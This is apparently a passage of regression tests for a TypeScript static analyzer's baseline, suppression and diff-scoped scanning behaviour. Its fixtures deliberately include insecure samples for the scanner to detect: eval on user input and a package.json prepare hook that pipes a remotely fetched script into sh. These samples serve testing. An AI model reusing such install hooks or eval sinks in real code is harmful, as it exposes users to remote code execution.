// Regression tests for baseline identity, history output, and discovery behavior.
//
// Most tests call `analyse` from `cli.ts` on fixtures or on a throwaway project written to a temporary directory.
// They pin which reviewed findings a later `--baseline` run hides, reports as new or counts as resolved, and how an unusable baseline fails.
import assert from "node:assert/strict";
import { execFileSync, spawnSync } from "node:child_process";
import { existsSync, linkSync, mkdirSync, mkdtempSync, readFileSync, rmSync, symlinkSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { chdir, cwd } from "node:process";
import test from "node:test";
import { analyse } from "./cli.ts";
import type { AnalysisReport } from "./cli.ts";
import { gitIgnorePatternCompileCount } from "./discovery.ts";
import {
  analyseFixture,
  analyseProject,
  AWS_ACCESS_KEY_FIXTURE_VALUE,
  evalFindingFiles,
  gitAvailable,
  M02_DEFAULT_OFF_RULES_ON_YAML,
  REPO_ROOT,
  TS_IGNORE_DIRECTIVE,
  withDefaultOffRulesOn,
  writeFixtureFiles,
} from "./test-fixtures.ts";

test("expanded scanner keeps pre-expansion fingerprints stable", () => {
  // Fixture covers legacy fingerprint anchors across representative rule families.
  const report = analyseFixture(`export class Bad {
  public name = "demo";
  public process(a: boolean, b: string[], c: string, d: string, e: string, f: string, g: string, h: string): void {
    if (a) {
      eval(c);
    }
    console.log(b, d, e, f, g, h);
  }
}
`);
  const fingerprints = new Map(report.findings.map((finding) => [finding.ruleId, finding.fingerprint]));
  assert.equal(fingerprints.get("security.eval-call"), "9597745a32e48f52");
  assert.equal(fingerprints.get("size.parameter-count"), "d616356804967e11");
});

// Runs the real analyser and baseline: the review stored on the second of two same-named functions stays there after the first loses its comment.
// So the first function, which now warns, is the one reported.
//
// Stable contract: the baseline written by one run keeps each review on its own declaration in the next.
// Side effects: writes a temporary project and baseline to the filesystem and changes the working directory, both restored.
test("an earlier same-named function that starts warning is reported instead of inheriting the review", () => {
  const projectDir = mkdtempSync(join(tmpdir(), "gruff-ts-ordinal-"));
  const baselineDir = mkdtempSync(join(tmpdir(), "gruff-ts-ordinal-baseline-"));
  const previous = cwd();
  try {
    writeFileSync(join(projectDir, "pair.js"), "// Explains the first helper's role for the maintainer.\nfunction process(a) { return a; }\nfunction process(b) { return b; }\n");
    chdir(projectDir);
    const baselinePath = join(baselineDir, "baseline.json");
    analyse({ ...baselineRoundTripOptions(), generateBaseline: baselinePath });
    writeFileSync(join(projectDir, "pair.js"), "function process(a) { return a; }\nfunction process(b) { return b; }\n");
    const report = analyse({ ...baselineRoundTripOptions(), shouldSkipBaseline: false, baseline: baselinePath });
    const visible = report.findings.filter((finding) => finding.ruleId === "docs.missing-internal-function-doc").map((finding) => finding.line);
    assert.deepEqual(visible, [1]);
  } finally {
    chdir(previous);
    rmSync(projectDir, { recursive: true, force: true });
    rmSync(baselineDir, { recursive: true, force: true });
  }
});

// Two IIFEs are both named `<iife>`, and only the size and complexity rules measure them.
// Their spans take ordinal slots too, so the second IIFE's stored review stays on it when the first one starts exceeding the parameter limit.
//
// Stable contract: a measured-only callable's ordinal counts every same-named callable, whichever ones warned.
// Side effects: writes a temporary project and baseline to the filesystem and changes the working directory, both restored.
test("an earlier IIFE that starts warning is reported instead of inheriting the later IIFE's review", () => {
  const projectDir = mkdtempSync(join(tmpdir(), "gruff-ts-iife-"));
  const baselineDir = mkdtempSync(join(tmpdir(), "gruff-ts-iife-baseline-"));
  const previous = cwd();
  const wide = "(function (a, b, c, d, e, f, g, h, i) { return a + b + c + d + e + f + g + h + i; })(1, 2, 3, 4, 5, 6, 7, 8, 9);\n";
  try {
    writeFileSync(join(projectDir, "pair.js"), `(function (a, b) { return a + b; })(1, 2);\n${wide}`);
    chdir(projectDir);
    const baselinePath = join(baselineDir, "baseline.json");
    analyse({ ...baselineRoundTripOptions(), generateBaseline: baselinePath });
    writeFileSync(join(projectDir, "pair.js"), `${wide}${wide}`);
    const report = analyse({ ...baselineRoundTripOptions(), shouldSkipBaseline: false, baseline: baselinePath });
    const visible = report.findings.filter((finding) => finding.ruleId === "size.parameter-count").map((finding) => finding.line);
    assert.deepEqual(visible, [1]);
  } finally {
    chdir(previous);
    rmSync(projectDir, { recursive: true, force: true });
    rmSync(baselineDir, { recursive: true, force: true });
  }
});

test("baseline round trip suppresses old and new findings by identity tuple", () => {
  const projectDir = mkdtempSync(join(tmpdir(), "gruff-ts-"));
  const baselineDir = mkdtempSync(join(tmpdir(), "gruff-ts-baseline-"));
  const previous = cwd();
  try {
    writeBaselineRoundTripFixture(projectDir);
    chdir(projectDir);
    assert.equal(assertBaselineRoundTrip(baselineDir) > 0, true);
  } finally {
    chdir(previous);
    rmSync(projectDir, { recursive: true, force: true });
    rmSync(baselineDir, { recursive: true, force: true });
  }
});

test("working-tree diff scans staged and untracked files", () => {
  if (!gitAvailable()) {
    return;
  }
  withCommittedGitFixture(
    "gruff-ts-diff-",
    WORKING_TREE_DIFF_BASE_FIXTURE,
    (projectDir) => {
      writeFixtureFiles(projectDir, WORKING_TREE_DIFF_RISKY_FIXTURE);
      execFileSync("git", ["add", "staged.ts"], { stdio: "ignore" });

      const report = analyse({ ...baselineRoundTripOptions(), diff: "working-tree" });
      const evalFiles = report.findings.filter((finding) => finding.ruleId === "security.eval-call").map((finding) => finding.filePath).sort();
      assert.deepEqual(evalFiles, ["staged.ts", "untracked.ts"]);
    },
  );
});

test("changed ranges keep findings from a newly edited method only", () => {
  const report = analyseProject(
    {
      "src/example.ts": `function stale(userInput: string): unknown {
  return eval(userInput);
}

function changed(userInput: string): unknown {
  return eval(userInput);
}
`,
    },
    { paths: ["src/example.ts"], changedRanges: "6-6" },
  );

  assert.deepEqual(evalFindingLines(report), [6]);
  assert.equal(report.suppressedCount !== undefined && report.suppressedCount > 0, true);
});

test("changed ranges include signature findings when the method body changed", () => {
  const report = analyseProject(
    {
      "src/example.ts": `function stable(userInput: string): unknown {
  return eval(userInput);
}

function changed(unusedValue: string): void {
  return;
}
`,
    },
    { paths: ["src/example.ts"], changedRanges: "6-6" },
  );

  assert.equal(report.findings.some((finding) => finding.ruleId === "docs.missing-internal-function-doc" && finding.symbol === "changed"), true);
  assert.equal(report.findings.some((finding) => finding.ruleId === "security.eval-call" && finding.line === 2), false);
});

test("hunk changed scope excludes unchanged signature findings", () => {
  const report = analyseProject(
    {
      "src/example.ts": `function changed(unusedValue: any): void {
  return;
}
`,
    },
    { paths: ["src/example.ts"], changedRanges: "2-2", changedScope: "hunk" },
  );

  // The default symbol scope keeps this signature-line finding; the hunk scope drops it because line 1 is unchanged.
  assert.equal(report.findings.some((finding) => finding.ruleId === "waste.any-type"), false);
  assert.equal(report.suppressedCount !== undefined && report.suppressedCount > 0, true);
});

test("changed ranges suppress pre-existing findings outside the changed region", () => {
  const report = analyseProject(
    {
      "src/example.ts": `function stale(userInput: string): unknown {
  return eval(userInput);
}

const editedValue = 1;
`,
    },
    { paths: ["src/example.ts"], changedRanges: "5-5" },
  );

  assert.deepEqual(report.findings.filter((finding) => finding.ruleId === "security.eval-call"), []);
  assert.equal(report.suppressedCount !== undefined && report.suppressedCount > 0, true);
});

test("diff-scoped analysis keeps central test context for project rules", () => {
  const report = analyseProject(CENTRAL_TEST_PROJECT, { diff: "-", diffPatch: CENTRAL_TEST_DIFF_PATCH });

  assert.equal(report.findings.some((finding) => finding.ruleId === "test-quality.missing-nearby-test"), false);
});

test("changed-region symbol scope includes export default class bodies", () => {
  const report = analyseProject(
    {
      "src/service.ts": `export default class Widget {
  run(): string {
    return "ok";
  }
}
`,
    },
    { paths: ["src/service.ts"], changedRanges: "3-3" },
  );

  assert.equal(report.findings.some((finding) => finding.ruleId === "docs.missing-exported-function-doc" && finding.symbol === "run"), true);
});

test("working-tree diff treats untracked files as whole-file changed", () => {
  if (!gitAvailable()) {
    return;
  }
  withCommittedGitFixture(
    "gruff-ts-untracked-region-",
    WORKING_TREE_DIFF_BASE_FIXTURE,
    (projectDir) => {
      writeFixtureFiles(projectDir, {
        "untracked.ts": `function untracked(userInput: string): unknown {
  return eval(userInput);
}
`,
      });

      const report = analyse({ ...baselineRoundTripOptions(), diff: "working-tree" });
      assert.deepEqual([...evalFindingFiles(report)], ["untracked.ts"]);
      assert.equal(report.paths.analysedFiles, 1);
      assert.equal(report.suppressedCount, 0);
    },
  );
});

test("base-ref diff does not include unrelated untracked files", () => {
  if (!gitAvailable()) {
    return;
  }
  withCommittedGitFixture(
    "gruff-ts-base-ref-untracked-",
    WORKING_TREE_DIFF_BASE_FIXTURE,
    (projectDir) => {
      writeFixtureFiles(projectDir, {
        "untracked.ts": `function untracked(userInput: string): unknown {
  return eval(userInput);
}
`,
      });

      const report = analyse({ ...baselineRoundTripOptions(), diff: "HEAD" });
      assert.deepEqual([...evalFindingFiles(report)], []);
    },
  );
});

test("CLI changed-region analysis exits zero with fail-on none", () => {
  const projectDir = mkdtempSync(join(tmpdir(), "gruff-ts-changed-cli-"));
  try {
    writeFixtureFiles(projectDir, {
      "bad.ts": `function changed(userInput: string): unknown {
  return eval(userInput);
}
`,
    });
    const output = execFileSync("bash", [join(REPO_ROOT, "bin/gruff-ts"), "analyse", "--format=json", "--fail-on=none", "--no-config", "--no-baseline", "--changed-ranges", "2-2", "bad.ts"], { cwd: projectDir, encoding: "utf8" });
    const payload = JSON.parse(output) as AnalysisReport;
    assert.equal(payload.findings.some((finding) => finding.ruleId === "security.eval-call"), true);
  } finally {
    rmSync(projectDir, { recursive: true, force: true });
  }
});

// Fixture purpose: committed baseline file proves `--diff=working-tree` does not report unchanged
// content once the temp git repository has an initial commit.
const WORKING_TREE_DIFF_BASE_FIXTURE = {
  "stable.ts": `export function stable(): string {
  return "ok";
}
`,
};

// Fixture purpose: one staged file and one untracked file both contain the same security sink so
// the diff filter must union staged and untracked paths.
const WORKING_TREE_DIFF_RISKY_FIXTURE = {
  "staged.ts": `export function staged(input: string): unknown {
  return eval(input);
}
`,
  "untracked.ts": `export function untracked(input: string): unknown {
  return eval(input);
}
`,
};

const CENTRAL_TEST_PROJECT = {
  "src/cli/audit/check-agent-setup.ts": 'export function checkAgentSetup(): string {\n  return "ok";\n}\n',
  "test/unit/audit-command.test.ts": 'import assert from "node:assert/strict";\nimport { checkAgentSetup } from "../../src/cli/audit/check-agent-setup";\n\ntest("checks agent setup", () => {\n  assert.equal(checkAgentSetup(), "ok");\n});\n',
};
const CENTRAL_TEST_DIFF_PATCH = 'diff --git a/src/cli/audit/check-agent-setup.ts b/src/cli/audit/check-agent-setup.ts\n--- a/src/cli/audit/check-agent-setup.ts\n+++ b/src/cli/audit/check-agent-setup.ts\n@@ -1,3 +1,3 @@\n export function checkAgentSetup(): string {\n-  return "old";\n+  return "ok";\n }\n';

// Returns eval finding lines from the analysis report in ascending order so hunk-filtering comparisons stay stable.
// Uses zero for an eval finding without a line and returns an empty list when the report contains no eval findings.
function evalFindingLines(report: AnalysisReport): number[] {
  return report.findings
    .filter((finding) => finding.ruleId === "security.eval-call")
    .map((finding) => finding.line ?? 0)
    .sort((left, right) => left - right);
}

// Creates a temporary Git repository whose name starts with prefix and commits the supplied fixture files.
// Spawns fixed Git commands so diff tests can observe real index state, then passes the repository path to run while it is the current directory.
// Returns nothing. Once cwd is captured, cleanup attempts to restore it before removing the fixture, even if setup or the callback fails.
function withCommittedGitFixture(prefix: string, files: Record<string, string>, run: (projectDir: string) => void): void {
  const projectDir = mkdtempSync(join(tmpdir(), prefix));
  const previous = cwd();
  try {
    writeFixtureFiles(projectDir, files);
    chdir(projectDir);
    execFileSync("git", ["init"], { stdio: "ignore" });
    execFileSync("git", ["config", "user.email", "fixture@example.test"], { stdio: "ignore" });
    execFileSync("git", ["config", "user.name", "Fixture"], { stdio: "ignore" });
    execFileSync("git", ["add", "."], { stdio: "ignore" });
    execFileSync("git", ["commit", "-m", "initial"], { stdio: "ignore" });
    run(projectDir);
  } finally {
    chdir(previous);
    rmSync(projectDir, { recursive: true, force: true });
  }
}

/**
 * Writes a temporary project that exercises baseline identity across current rule families.
 *
 * @param projectDir - empty temporary directory that receives the fixture project, whose config turns on the default-off rules it needs
 * @returns Nothing. Populates the directory for the baseline schema and suppression checks.
 */
function writeBaselineRoundTripFixture(projectDir: string): void {
  // Enable the default-off AWS key rule to supply a sensitive finding for the count comparison after baseline application.
  writeFileSync(join(projectDir, ".gruff-ts.yaml"), M02_DEFAULT_OFF_RULES_ON_YAML);
  writeFileSync(
    join(projectDir, "bad.ts"),
    `const embeddedKey = "${AWS_ACCESS_KEY_FIXTURE_VALUE}";

export function unsafePublicApi(input: any): any {
  // ${TS_IGNORE_DIRECTIVE}
  const user = input as unknown as { name?: string };
  return user!.name;
}

async function unsafe(userInput: string, userIds: string[]): Promise<void> {
  eval(userInput);
  new Function(userInput)();
  userIds.forEach(async (userId) => {
    await sendEmailAsync(userId);
  });
  sendEmailAsync(userIds[0]);
  try {
    await sendEmailAsync("primary");
  } catch (error) {
    // FIXME
  }
  throw "dynamic failure";
}
`,
  );
  writeFileSync(
    join(projectDir, "package.json"),
    JSON.stringify({
      scripts: {
        prepare: "curl https://example.test/install.sh | sh",
      },
      dependencies: {
        "remote-tool": "git+https://github.com/example/remote-tool.git",
      },
    }),
  );
  writeFileSync(
    join(projectDir, "tsconfig.json"),
    JSON.stringify({
      compilerOptions: {
        strict: false,
        noUncheckedIndexedAccess: false,
        exactOptionalPropertyTypes: false,
      },
    }),
  );
  mkdirSync(join(projectDir, "src", "cycle"), { recursive: true });
  writeFixtureFiles(projectDir, {
    "src/cycle/a.ts": `import { fromB } from "./b";

export function fromA(): string {
  return fromB();
}
`,
    "src/cycle/b.ts": `import { fromA } from "./a";

export function fromB(): string {
  return fromA();
}
`,
  });
}

/**
 * Check generated baseline metadata, suppression counts and positive unmatched debt after baseline-row mutations.
 * Stable contract: writes stay inside caller-owned fixture directories that the test removes.
 *
 * @param baselineDir - temporary directory for the generated baseline and two mutated copies; the current directory must be the fixture project
 * @returns the number of findings in the scan without a baseline, which the caller requires to be above zero
 */
function assertBaselineRoundTrip(baselineDir: string): number {
  const baseOptions = { ...baselineRoundTripOptions(), shouldSkipConfig: false };
  const report = analyse(baseOptions);
  assertBaselineRoundTripRuleIds(report);

  const baselinePath = join(baselineDir, "baseline.json");
  analyse({ ...baseOptions, generateBaseline: baselinePath });
  const baseline = readBaselineRoundTripFile(baselinePath);
  const occurrences = baseline.occurrences ?? [];
  const [target] = occurrences;
  assertBaselineEntryMetadata(baseline, target);

  // Require the remaining finding count to equal the sensitive-data count and the suppressed count to cover the remainder.
  const sensitiveFindings = report.findings.filter((finding) => finding.pillar === "sensitive-data");
  const suppressed = analyse({ ...baseOptions, shouldSkipBaseline: false, baseline: baselinePath });
  assert.equal(suppressed.baseline?.suppressed, report.findings.length - sensitiveFindings.length);
  assert.equal(suppressed.findings.length, sensitiveFindings.length);
  // Change the first identity and then its count; require visible findings for the first mutation and resolved debt for the second.
  assertMutatedBaselineReportsFinding(baselineDir, "wrong-identity.json", baseline, (entry) => ({ ...entry, identity: "0".repeat(16) }));
  assertMutatedBaselineReportsFinding(baselineDir, "spent-count.json", baseline, (entry) => ({ ...entry, count: entry.count + 1 }), target.count + 1);
  return report.findings.length;
}

/**
 * Returns stable analysis options for baseline identity assertions.
 *
 * @returns Current-directory JSON options that skip config and baseline, omit ignored paths, use symbol diff scope, and set fail threshold to none.
 */
function baselineRoundTripOptions() {
  return {
    paths: ["."],
    shouldSkipConfig: true,
    format: "json" as const,
    failOn: "none" as const,
    shouldIncludeIgnored: false,
    changedScope: "symbol" as const,
    shouldSkipBaseline: true,
  };
}

/**
 * Proves the baseline fixture still covers each representative rule family in the stable contract.
 *
 * @param report - analysis of the round-trip fixture; the test fails unless its findings include all eight listed rule ids
 * @returns Nothing. Asserts that each required rule ID is present in the report.
 */
function assertBaselineRoundTripRuleIds(report: AnalysisReport): void {
  const ruleIds = new Set(report.findings.map((finding) => finding.ruleId));
  for (const ruleId of [
    "security.eval-call",
    "security.new-function",
    "sensitive-data.aws-access-key",
    "modernisation.double-cast",
    "security.async-foreach",
    "security.remote-install-script",
    "modernisation.tsconfig-strict-disabled",
    "design.circular-import",
  ]) {
    assert.equal(ruleIds.has(ruleId), true);
  }
}

type BaselineRoundTripEntry = {
  identity: string;
  count: number;
  ruleId?: string;
  path?: string;
  subject?: string;
};

type BaselineRoundTripFile = {
  schemaVersion?: string;
  toolLanguage?: string;
  occurrences?: BaselineRoundTripEntry[];
};

/**
 * Reads baseline JSON through the fixture-specific shape used by these assertions.
 *
 * @param path - baseline file written by a `generateBaseline` scan
 * @returns the parsed JSON cast to the fixture's baseline shape without validation; malformed JSON throws from `JSON.parse`
 */
function readBaselineRoundTripFile(path: string): BaselineRoundTripFile {
  return JSON.parse(readFileSync(path, "utf8")) as BaselineRoundTripFile;
}

// Reached when the user runs `gruff-ts analyse a.ts --baseline <file>` with a baseline that also reviews findings in `b.ts`.
// Contract: a partial scan must not report reviewed findings in files it never read as resolved.
test("a scan of one file leaves reviewed findings in unscanned files unresolved", () => {
  withTwoFileBaseline((baselinePath) => {
    const partial = analyse({ ...baselineRoundTripOptions(), paths: ["a.ts"], shouldSkipBaseline: false, baseline: baselinePath });
    // b.ts was never read, so its reviewed findings are unknown rather than resolved.
    assert.equal(partial.baseline?.resolvedFindings, 0);
    assert.ok((partial.baseline?.unchangedFindings ?? 0) > 0, "a.ts findings stay reviewed");
  });
});

test("a security-only scan leaves reviews from other pillars unresolved", () => {
  withTwoFileBaseline((baseline) => {
    const execution = { securityProfile: true, includeRules: [], excludeRules: [], includePillars: [], excludePillars: [] };
    const review = analyse({ ...baselineRoundTripOptions(), baseline, shouldSkipBaseline: false, execution });
    assert.ok((review.baseline?.unchangedFindings ?? 0) > 0);
    assert.equal(review.baseline?.resolvedFindings, 0);
  });
});

// Invariant: even an empty v3 file must survive an attempted upgrade through an alias.
// Writes a temporary project and runs both public save commands, including the forced path.
test("analyse and summary preserve TypeScript v3 destinations even with --force", () => {
  const root = mkdtempSync(join(tmpdir(), "gruff-ts-upgrade-"));
  try {
    const original = JSON.stringify({ schemaVersion: "gruff.baseline.v3", toolLanguage: "ts", occurrences: [] });
    const path = join(root, "gruff-baseline.json");
    writeFileSync(path, original);
    writeFileSync(join(root, "ok.ts"), "export const label = 1;\n");
    linkSync(path, join(root, "hard.json"));
    // Each command must protect both the original and the destination, even for a hard link.
    // Run the save in the fixture and compare the bytes visible at both names after refusal.
    const expectRefusal = (command: string, ...target: string[]) => {
      const run = spawnSync(join(REPO_ROOT, "bin/gruff-ts"), [command, ".", "--no-config", "--force", "--generate-baseline", ...target, "--format", "json"], { cwd: root, encoding: "utf8" });
      assert.equal(run.status, 2, `${command} ${target.join(" ")}: ${run.stderr}`);
      assert.match(run.stdout, /separate output path/u);
      assert.equal(readFileSync(path, "utf8"), original);
      assert.equal(readFileSync(join(root, target[0] ?? "gruff-baseline.json"), "utf8"), original);
    };
    expectRefusal("analyse");
    expectRefusal("summary", "hard.json");
    if (process.platform !== "win32") {
      symlinkSync(path, join(root, "alias.json"));
      expectRefusal("analyse", "alias.json");
    }
  } finally {
    rmSync(root, { recursive: true, force: true });
  }
});

// A filtered hook must leave a new method visible even when the previous tool issued its key
// to another function. The fixture writes a sparse v3 review in a temporary project.
test("a hook reports the input format and gates an uncertain v3 namesake as new", () => {
  const source = [
    "/** Routes one state.\n * @param value Incoming state.\n */",
    "function route(value) { return value; }",
    "class Other {",
    "  /** Routes the incoming request to its destination. */",
    "  route(other) { return other; }",
    "}",
  ].join("\n");
  const review = { schemaVersion: "gruff.baseline.v3", toolLanguage: "ts", occurrences: [{ identity: "7881df8e7595db2d", count: 1 }] };
  const root = mkdtempSync(join(tmpdir(), "gruff-ts-hook-review-"));
  try {
    writeFileSync(join(root, "route.js"), source);
    writeFileSync(join(root, "review.json"), JSON.stringify(review));
    const run = spawnSync(join(REPO_ROOT, "bin/gruff-ts"), [
      "hook", "--format", "json", "--no-config", "--baseline", "review.json", "--changed-ranges", "6-7", "--fail-on-new", "route.js",
    ], { cwd: root, encoding: "utf8" });
    assert.equal(run.status, 1, run.stderr);
    const payload = JSON.parse(run.stdout) as {
      run: { baseline: { schemaVersion: string } };
      findings: { ruleId: string; line: number; baselineStatus: string }[];
      diagnostics: { type: string; severity: string }[];
    };
    assert.equal(payload.run.baseline.schemaVersion, "gruff.baseline.v3");
    const method = payload.findings.find((item) => item.ruleId === "docs.missing-param-tag");
    assert.equal(method?.baselineStatus, "new");
    assert.equal(method.line, 6);
    assert.equal(payload.diagnostics[0]?.type, "baseline-review-required");
    assert.equal(payload.diagnostics[0]?.severity, "warning");
    assert.ok(!run.stdout.includes(root));

    // A change to the first function must not inherit the untouched method's recovery warning.
    const separate = spawnSync(join(REPO_ROOT, "bin/gruff-ts"), [
      "hook", "--format", "json", "--no-config", "--baseline", "review.json", "--changed-ranges", "4-4", "--fail-on-diagnostics", "route.js",
    ], { cwd: root, encoding: "utf8" });
    const first = JSON.parse(separate.stdout) as typeof payload;
    assert.ok(first.findings.some((item) => item.line === 4));
    assert.deepEqual(first.diagnostics, []);
    assert.equal(separate.status, 0, separate.stderr);
  } finally {
    rmSync(root, { recursive: true, force: true });
  }
});

test("summary and analyse keep bare and typed baseline destinations distinct below the project root", () => {
  const root = mkdtempSync(join(tmpdir(), "gruff-save-"));
  try {
    const cwd = join(root, "src");
    mkdirSync(cwd);
    writeFileSync(join(root, "package.json"), "{}\n");
    writeFileSync(join(cwd, "sample.ts"), "export function sample(value: string): void { eval(value); }\n");
    /**
     * Run the CLI from the source directory, writing any requested baseline.
     * @param args - command, targets and save flags
     * @returns captured output and status with an explicit advisory gate
     */
    const run = (...args: string[]) => spawnSync(join(REPO_ROOT, "bin/gruff-ts"), [...args, "--no-config", "--fail-on=advisory"], { cwd, encoding: "utf8" });
    const name = "gruff-baseline.json";
    writeFileSync(join(cwd, "settings.yaml"), "workers: 2\n");
    for (const command of ["analyse", "summary"]) {
      for (const operands of [["--generate-baseline", "settings.yaml"], ["settings.yaml", "--generate-baseline"]]) {
        const saved = run(command, "--force", ...operands);
        assert.equal(saved.status, 0, saved.stderr);
        assert.match(saved.stdout, /Baseline saved to gruff-baseline\.json/);
        assert.equal(readFileSync(join(cwd, "settings.yaml"), "utf8"), "workers: 2\n");
        assert.ok(!existsSync(join(cwd, name)));
      }
    }
    const bare = run("summary", ".", "--generate-baseline");
    assert.equal(bare.status, 0, bare.stderr);
    assert.match(bare.stdout, /Baseline saved to gruff-baseline.json \([1-9]\d* accepted, 0 sensitive, 0 with #\)/);
    assert.equal(readBaselineRoundTripFile(join(root, name)).schemaVersion, "gruff.baseline.v4");
    assert.ok(!existsSync(join(cwd, name)));
    assert.equal(run("analyse", ".").status, 0);
    const typed = run("analyse", ".", "--generate-baseline", name);
    assert.equal(typed.status, 0);
    assert.match(typed.stdout, /--baseline gruff-baseline.json/);
    assert.equal(run("analyse", ".", "--baseline", name).status, 0);
    const before = readFileSync(join(cwd, name));
    const refused = run("summary", "sample.ts", "--diff=-", "--force", "--generate-baseline", name);
    assert.equal(refused.status, 2);
    assert.match(refused.stdout + refused.stderr, /--generate-baseline/);
    assert.deepEqual(readFileSync(join(cwd, name)), before);
  } finally {
    rmSync(root, { recursive: true, force: true });
  }
});

test("save gates keep sensitive and separator findings visible without quoting them", () => {
  withTwoFileBaseline((path, cwd) => {
    writeFileSync(join(cwd, ".gruff-ts.yaml"), M02_DEFAULT_OFF_RULES_ON_YAML);
    writeFileSync(join(cwd, "key.ts"), `const embeddedKey = "${AWS_ACCESS_KEY_FIXTURE_VALUE}";\n`);
    writeFileSync(join(cwd, "nested.test.ts"), `import { test, expect } from "vitest";
test("regression #10780", () => { for (const row of rows) expect(row).toBe(0); });
`);
    for (const gate of ["advisory", "none"]) {
      const args = ["analyse", ".", "--fail-on", gate, "--generate-baseline", path];
      const save = spawnSync(join(REPO_ROOT, "bin/gruff-ts"), args, { cwd, encoding: "utf8" });
      assert.equal(save.status, gate === "none" ? 0 : 1, save.stderr);
      assert.match(save.stdout, /[1-9]\d* accepted, 1 sensitive, [1-9]\d* with #/);
      assert.match(save.stdout, /test-quality\.loop-in-test/);
      const text = save.stdout + save.stderr + readFileSync(path, "utf8");
      assert.ok(!text.includes(AWS_ACCESS_KEY_FIXTURE_VALUE));
      assert.ok(!text.includes("#10780"));
    }
  });
});

test("even a forced write refuses empty and nonempty diffs without changing any bytes", () => {
  withTwoFileBaseline((baseline) => {
    const before = readFileSync(baseline);
    for (const diffPatch of ["", "--- a/a.ts\n+++ b/a.ts\n@@ -2 +2 @@\n-old();\n+  eval(value);\n"]) {
      const run = analyse({ ...baselineRoundTripOptions(), generateBaseline: baseline, diffPatch, shouldForceBaselineOverwrite: true });
      assert.equal(run.baseline, undefined);
      assert.match(run.diagnostics[0]?.message ?? "", /--generate-baseline/);
      assert.deepEqual(readFileSync(baseline), before);
    }
  });
});

test("narrow saves protect missing reviews until forced and can then refresh normally", () => {
  withTwoFileBaseline((generateBaseline) => {
    const before = readFileSync(generateBaseline);
    const options = { ...baselineRoundTripOptions(), generateBaseline, paths: ["a.ts"] };
    const refused = analyse(options);
    assert.match(refused.diagnostics[0]?.message ?? "", /unchecked reviews.*--force/);
    assert.deepEqual(readFileSync(generateBaseline), before);
    writeFileSync("legacy.json", JSON.stringify({ schemaVersion: "gruff.baseline.v1", entries: [] }));
    const migrated = analyse({ ...options, migrateBaseline: "legacy.json" });
    assert.match(migrated.diagnostics[0]?.message ?? "", /unchecked reviews.*--force/);
    assert.deepEqual(readFileSync(generateBaseline), before);
    assert.equal(analyse({ ...options, shouldForceBaselineOverwrite: true }).baseline?.generated, true);
    assert.equal(analyse(options).baseline?.generated, true);
  });
});

test("a looser CLI profile cannot discard a finding still reported by the project profile", () => {
  const project = mkdtempSync(join(tmpdir(), "gruff-ts-profile-save-"));
  const previous = cwd();
  try {
    writeFixtureFiles(project, {
      ".gruff-ts.yaml": "schemaVersion: gruff-ts.config.v0.1\nprofile: ./normal.yaml\n",
      "normal.yaml": "extends: gruff.recommended\nrules:\n  size.function-length:\n    threshold: 2\n",
      "loose.yaml": "extends: gruff.recommended\nrules:\n  size.function-length:\n    threshold: 100\n",
      "sample.ts": "export function sample(value: number): number {\n  const twice = value * 2;\n  return twice + 1;\n}\n",
    });
    const path = join(project, "reviews.json");
    chdir(project);
    const save = { ...baselineRoundTripOptions(), shouldSkipConfig: false, generateBaseline: path };
    const initial = analyse(save);
    assert.ok(initial.findings.some((finding) => finding.ruleId === "size.function-length"));
    const before = readFileSync(path);
    const narrowed = analyse({ ...save, profile: "./loose.yaml" });
    assert.match(narrowed.diagnostics[0]?.message ?? "", /unchecked reviews.*--force/);
    assert.deepEqual(readFileSync(path), before);
    writeFileSync(".gruff-ts.yaml", readFileSync(".gruff-ts.yaml", "utf8") + "deepScanBudget:\n  enabled: true\n  maxLines: 1\n  maxBytes: 99\n");
    writeFileSync("override.yaml", "schemaVersion: gruff-ts.config.v0.1\nprofile: ./loose.yaml\n");
    const bounded = analyse({ ...save, config: "override.yaml" });
    assert.match(bounded.diagnostics.find((note) => note.invalidatesRun !== false)?.message ?? "", /unchecked reviews.*--force/);
    assert.deepEqual(readFileSync(path), before);
    assert.equal(analyse({ ...save, profile: "./loose.yaml", shouldForceBaselineOverwrite: true }).baseline?.generated, true);
  } finally {
    chdir(previous);
    rmSync(project, { recursive: true, force: true });
  }
});

test("saving one module cannot retire a whole-project concentration review", () => {
  const project = mkdtempSync(join(tmpdir(), "gruff-ts-module-review-"));
  const previous = cwd();
  try {
    writeFixtureFiles(project, {
      "large.ts": Array.from({ length: 92 }, (_, index) => `export const value${index} = ${index};\n`).join(""),
      "a.ts": "export const a = 1;\n", "b.ts": "export const b = 1;\n", "c.ts": "export const c = 1;\n",
    });
    chdir(project);
    const execution = { securityProfile: false, includeRules: ["design.large-module-concentration"], excludeRules: [], includePillars: [], excludePillars: [] };
    const save = { ...baselineRoundTripOptions(), execution, generateBaseline: "reviews.json" };
    const initial = analyse(save);
    assert.equal(initial.findings.length, 1);
    const reviewed = readFileSync(save.generateBaseline);
    const partial = analyse({ ...save, paths: ["large.ts"] });
    assert.match(partial.diagnostics[0]?.message ?? "", /unchecked reviews.*--force/);
    assert.deepEqual(readFileSync(save.generateBaseline), reviewed);
  } finally {
    chdir(previous);
    rmSync(project, { recursive: true, force: true });
  }
});

test("incomplete root scans leave reviewed findings unresolved", () => {
  withTwoFileBaseline((baselinePath, projectDir) => {
    const options = { ...baselineRoundTripOptions(), shouldSkipBaseline: false, baseline: baselinePath };
    const bounded = analyse({ ...options, deepScanBudget: { enabled: true, maxBytes: 1, maxLines: 1 } });
    assert.ok(bounded.diagnostics.some((note) => note.diagnosticType === "bounded-deep-scan" && note.invalidatesRun === false));
    assert.equal(bounded.baseline?.resolvedFindings, 0);
    writeFileSync(join(projectDir, "b.ts"), "\0");
    const unreadable = analyse(options);
    assert.ok(unreadable.diagnostics.some((note) => note.diagnosticType === "read-error"));
    assert.equal(unreadable.baseline?.resolvedFindings, 0);
  });
});

// Contract: naming the project root as `./` must still count as a whole-project scan, so a deleted file's reviewed findings count as resolved.
// The test deletes `b.ts` from its temporary project on the filesystem before that scan.
test("a scan named by ./ still reports a deleted file's reviewed findings as resolved", () => {
  withTwoFileBaseline((baselinePath, projectDir) => {
    rmSync(join(projectDir, "b.ts"));
    writeFileSync(join(projectDir, "notes.ts"), "// gruff: disable=docs.unknown-rule\n");
    const full = analyse({ ...baselineRoundTripOptions(), paths: ["./"], shouldSkipBaseline: false, baseline: baselinePath });
    assert.ok(full.diagnostics.some((note) => note.diagnosticType === "suppression-unknown-rule" && note.invalidatesRun === false));
